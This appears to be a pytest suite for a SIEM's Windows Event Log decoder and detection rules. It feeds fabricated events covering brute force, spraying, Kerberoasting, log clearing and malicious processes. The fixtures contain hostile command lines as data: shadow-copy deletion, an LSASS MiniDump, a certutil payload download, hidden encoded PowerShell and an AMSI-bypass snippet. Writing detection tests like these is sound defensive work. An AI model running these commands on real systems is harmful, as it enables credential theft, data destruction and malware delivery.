"""Windows Event Log decoding and detection (platform-independent: uses rendered XML fixtures)."""
from xml.sax.saxutils import escape

import pytest

from defsiem.decoders import decode
from defsiem.engine import Engine, load_rules
from defsiem.intel import IntelStore
from defsiem.schema import get_field
from defsiem.server.core import BUILTIN_RULES

NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def evt(event_id, data=None, channel="Security", provider="Microsoft-Windows-Security-Auditing",
        computer="WS01.corp.local", time="2026-12-24T07:00:01.1234567Z", record=1000, user_data=None, unnamed=None):
    parts = [f"<Event xmlns='{NS}'><System><Provider Name='{provider}' Guid='{{54849625-5478-4994-a5ba-3e3b0328c30d}}'/>",
             f"<EventID>{event_id}</EventID><Version>0</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode>",
             f"<Keywords>0x8010000000000000</Keywords><TimeCreated SystemTime='{time}'/>",
             f"<EventRecordID>{record}</EventRecordID><Correlation/><Execution ProcessID='636' ThreadID='700'/>",
             f"<Channel>{channel}</Channel><Computer>{computer}</Computer><Security/></System>"]
    if user_data:
        tag, fields = user_data
        inner = "".join(f"<{k}>{escape(v)}</{k}>" for k, v in fields.items())
        parts.append(f"<UserData><{tag} xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'>{inner}</{tag}></UserData>")
    else:
        body = "".join(f"<Data Name='{k}'>{escape(str(v))}</Data>" for k, v in (data or {}).items())
        body += "".join(f"<Data>{escape(v)}</Data>" for v in (unnamed or []))
        parts.append(f"<EventData>{body}</EventData>")
    parts.append("</Event>")
    return "".join(parts)


def logon_failure(user, ip, status="0xc000006a", logon_type="3"):
    return evt(4625, {"SubjectUserSid": "S-1-0-0", "SubjectUserName": "-", "TargetUserName": user,
                      "TargetDomainName": "CORP", "Status": "0xc000006d", "SubStatus": status,
                      "LogonType": logon_type, "WorkstationName": "KALI", "IpAddress": ip, "IpPort": "51515",
                      "AuthenticationPackageName": "NTLM", "ProcessName": "-"})


def logon_success(user, ip, logon_type="10"):
    return evt(4624, {"TargetUserName": user, "TargetDomainName": "CORP", "LogonType": logon_type,
                      "IpAddress": ip, "IpPort": "50001", "AuthenticationPackageName": "Negotiate",
                      "TargetLogonId": "0x3e7", "WorkstationName": "KALI"})


@pytest.fixture(scope="module")
def engine():
    intel = IntelStore()
    intel.add("domain", "evil-c2.example", "lab-feed")
    return Engine(load_rules([BUILTIN_RULES], intel), intel)


def fired(engine, xml):
    return {a["rule"]["id"] for a in engine.process(decode(xml, {"format": "windows_xml"}))}


def test_4625_decoding():
    ev = decode(logon_failure("administrator", "10.9.9.9", "0xc0000064"), {"format": "windows_xml"})
    assert get_field(ev, "event.module") == "windows"
    assert get_field(ev, "event.dataset") == "windows.security"
    assert get_field(ev, "event.code") == "4625"
    assert get_field(ev, "event.action") == "logon_failed"
    assert get_field(ev, "user.name") == "administrator"
    assert get_field(ev, "user.domain") == "CORP"
    assert get_field(ev, "source.ip") == "10.9.9.9"
    assert get_field(ev, "source.port") == 51515
    assert get_field(ev, "winlog.logon.type") == "network"
    assert get_field(ev, "winlog.logon.failure.reason") == "unknown_user"
    assert get_field(ev, "user.invalid") is True
    assert get_field(ev, "host.hostname") == "WS01.corp.local"
    assert ev["@timestamp"] == "2026-12-24T07:00:01.123+0000"
    assert get_field(ev, "winlog.event_data.WorkstationName") == "KALI"


def test_auto_detects_xml_and_rejects_dtd():
    assert get_field(decode(logon_failure("a", "10.0.0.1")), "event.module") == "windows"
    evil = "<!DOCTYPE x [<!ENTITY a 'b'>]>" + logon_failure("a", "10.0.0.1")
    assert get_field(decode(evil, {"format": "windows_xml"}), "event.module") != "windows"


def test_brute_force_then_success_and_spraying(engine):
    ids = set()
    for i in range(12):
        ids |= fired(engine, logon_failure(f"user{i}", "203.0.113.77"))
    assert {"DS-WIN-1001", "DS-WIN-1002", "DS-WIN-1003"} <= ids
    ids = fired(engine, logon_success("user4", "203.0.113.77"))
    assert {"DS-WIN-1004", "DS-WIN-1006"} <= ids


def test_service_install_seen_twice_alerts_once(engine):
    sys_ev = evt(7045, {"ServiceName": "dupsvc", "ImagePath": "cmd.exe /c whoami", "StartType": "demand start",
                        "AccountName": "LocalSystem"}, channel="System", provider="Service Control Manager", record=77)
    sec_ev = evt(4697, {"ServiceName": "dupsvc", "ServiceFileName": "cmd.exe /c whoami",
                        "SubjectUserName": "admin", "SubjectDomainName": "CORP"}, record=78)
    first, second = fired(engine, sys_ev), fired(engine, sec_ev)
    assert {"DS-WIN-4001", "DS-WIN-4003"} <= first
    assert not ({"DS-WIN-4001", "DS-WIN-4003"} & second)


def test_loopback_source_is_kept_and_summary_has_no_placeholders(engine):
    alerts = engine.process(decode(logon_failure("ghost", "127.0.0.1", "0xc0000064"), {"format": "windows_xml"}))
    a = next(x for x in alerts if x["rule"]["id"] == "DS-WIN-1001")
    assert a["source"]["ip"] == "127.0.0.1"
    assert "?" not in a["rule"]["summary"] and "ghost" in a["rule"]["summary"]


def test_ntlm_validation_without_address_does_not_create_second_spray_alert():
    rules = [r for r in load_rules([BUILTIN_RULES], IntelStore()) if r.id == "DS-WIN-1003"]
    e = Engine(rules)
    hits = []
    for i in range(12):
        hits += e.process(decode(logon_failure(f"x{i}", "127.0.0.1", "0xc0000064"), {"format": "windows_xml"}))
        hits += e.process(decode(evt(4776, {"TargetUserName": f"x{i}", "Workstation": "WS01", "Status": "0xc0000064"},
                                     record=900 + i), {"format": "windows_xml"}))
    assert len(hits) == 1 and hits[0]["source"]["ip"] == "127.0.0.1"


def test_rdp_from_inside_is_not_boundary_alert(engine):
    assert "DS-WIN-1006" not in fired(engine, logon_success("alice", "10.20.30.40"))


def test_privileged_group_and_account_lifecycle(engine):
    add = evt(4732, {"MemberName": "CN=mallory,OU=Users,DC=corp,DC=local", "MemberSid": "S-1-5-21-1",
                     "TargetUserName": "Administrators", "TargetDomainName": "Builtin",
                     "SubjectUserName": "helpdesk", "SubjectDomainName": "CORP"})
    ev = decode(add, {"format": "windows_xml"})
    assert get_field(ev, "user.target.name") == "mallory"
    assert get_field(ev, "group.name") == "Administrators"
    assert "DS-WIN-2001" in fired(engine, add)
    assert "DS-WIN-2002" in fired(engine, evt(4720, {"TargetUserName": "svc_backup2", "TargetDomainName": "CORP",
                                                    "SubjectUserName": "admin"}))
    assert "DS-WIN-1005" in fired(engine, evt(4740, {"TargetUserName": "bob", "CallerComputerName": "WS07"}))


def test_log_cleared_security_and_system(engine):
    sec = evt(1102, channel="Security", provider="Microsoft-Windows-Eventlog",
              user_data=("LogFileCleared", {"SubjectUserSid": "S-1-5-21-9", "SubjectUserName": "eve",
                                            "SubjectDomainName": "CORP"}))
    ev = decode(sec, {"format": "windows_xml"})
    assert get_field(ev, "user.name") == "eve"
    assert "DS-WIN-3001" in fired(engine, sec)
    sysclr = evt(104, channel="System", provider="Microsoft-Windows-Eventlog",
                 user_data=("LogFileCleared", {"SubjectUserName": "eve", "Channel": "Application"}))
    assert "DS-WIN-3001" in fired(engine, sysclr)


def test_service_install_and_suspicious_path(engine):
    ok = evt(7045, {"ServiceName": "Contoso Updater", "ImagePath": "C:\\Program Files\\Contoso\\upd.exe",
                    "StartType": "auto start", "AccountName": "LocalSystem"},
             channel="System", provider="Service Control Manager")
    ids = fired(engine, ok)
    assert "DS-WIN-4001" in ids and "DS-WIN-4003" not in ids
    bad = evt(7045, {"ServiceName": "xQz", "ImagePath": "%COMSPEC% /c powershell -nop -w hidden -enc SQBFAFgA",
                     "StartType": "demand start", "AccountName": "LocalSystem"},
              channel="System", provider="Service Control Manager", record=2)
    assert {"DS-WIN-4001", "DS-WIN-4003"} <= fired(engine, bad)


def test_4688_process_rules(engine):
    def proc(cmd, image="C:\\Windows\\System32\\cmd.exe", parent="C:\\Windows\\explorer.exe"):
        return evt(4688, {"SubjectUserName": "alice", "SubjectDomainName": "CORP", "NewProcessName": image,
                          "CommandLine": cmd, "ParentProcessName": parent, "NewProcessId": "0x1a2b"})
    assert "DS-WIN-5005" in fired(engine, proc("vssadmin.exe delete shadows /all /quiet",
                                               "C:\\Windows\\System32\\vssadmin.exe"))
    assert "DS-WIN-5002" in fired(engine, proc("rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full",
                                               "C:\\Windows\\System32\\rundll32.exe"))
    assert "DS-WIN-5004" in fired(engine, proc("certutil.exe -urlcache -split -f http://10.1.1.1/a.exe a.exe",
                                               "C:\\Windows\\System32\\certutil.exe"))
    ps = proc("powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
              "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
              "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE")
    assert {"DS-WIN-5001", "DS-WIN-5003"} <= fired(engine, ps)
    benign = proc("cmd.exe /c dir C:\\Users")
    assert not ({"DS-WIN-5001", "DS-WIN-5002", "DS-WIN-5003", "DS-WIN-5004", "DS-WIN-5005"} & fired(engine, benign))
    ev = decode(ps, {"format": "windows_xml"})
    assert get_field(ev, "process.name") == "powershell.exe"
    assert get_field(ev, "process.parent.name") == "WINWORD.EXE"


def test_sysmon_dns_hits_threat_intel_and_hashes(engine):
    dns = evt(22, {"QueryName": "cdn.evil-c2.example", "Image": "C:\\Users\\bob\\AppData\\Local\\Temp\\x.exe"},
              channel="Microsoft-Windows-Sysmon/Operational", provider="Microsoft-Windows-Sysmon")
    assert "DS-TI-7003" in fired(engine, dns)
    p1 = decode(evt(1, {"Image": "C:\\Temp\\a.exe", "CommandLine": "a.exe", "ParentImage": "C:\\Windows\\explorer.exe",
                        "User": "CORP\\bob", "ProcessId": "4242",
                        "Hashes": "SHA1=AA,MD5=BB,SHA256=CC1122,IMPHASH=DD"},
                    channel="Microsoft-Windows-Sysmon/Operational", provider="Microsoft-Windows-Sysmon"),
                {"format": "windows_xml"})
    assert get_field(p1, "event.module") == "sysmon"
    assert get_field(p1, "file.hash.sha256") == "cc1122"
    assert get_field(p1, "process.pid") == 4242


def test_powershell_scriptblock_and_defender(engine):
    sb = evt(4104, {"MessageNumber": "1", "MessageTotal": "1",
                    "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')",
                    "ScriptBlockId": "abc", "Path": ""},
             channel="Microsoft-Windows-PowerShell/Operational", provider="Microsoft-Windows-PowerShell")
    assert "DS-WIN-5001" in fired(engine, sb)
    mal = evt(1116, {"Threat Name": "Trojan:Win32/Wacatac.B!ml", "Path": "file:_C:\\Users\\bob\\x.exe",
                     "Detection User": "CORP\\bob"},
              channel="Microsoft-Windows-Windows Defender/Operational", provider="Microsoft-Windows-Windows Defender")
    assert "DS-WIN-6001" in fired(engine, mal)
    off = evt(5001, {}, channel="Microsoft-Windows-Windows Defender/Operational",
              provider="Microsoft-Windows-Windows Defender")
    assert "DS-WIN-3003" in fired(engine, off)


def test_kerberoasting_distinct_spns(engine):
    ids = set()
    for i in range(6):
        ids |= fired(engine, evt(4769, {"TargetUserName": "eve@CORP.LOCAL", "ServiceName": f"MSSQLSvc{i}",
                                        "TicketEncryptionType": "0x17", "IpAddress": "::ffff:10.0.0.66",
                                        "Status": "0x0"}, record=5000 + i))
    assert "DS-WIN-1007" in ids
    ev = decode(evt(4769, {"TargetUserName": "x", "ServiceName": "DC01$", "TicketEncryptionType": "0x12",
                           "IpAddress": "::ffff:10.0.0.66", "Status": "0x0"}), {"format": "windows_xml"})
    assert get_field(ev, "source.ip") == "10.0.0.66"


def test_unnamed_eventdata_becomes_message():
    ev = decode(evt(999, unnamed=["DefSIEM test marker 42"], channel="Application", provider="DefSIEMTest"),
                {"format": "windows_xml"})
    assert get_field(ev, "message") == "DefSIEM test marker 42"
    assert get_field(ev, "event.dataset") == "windows.application"
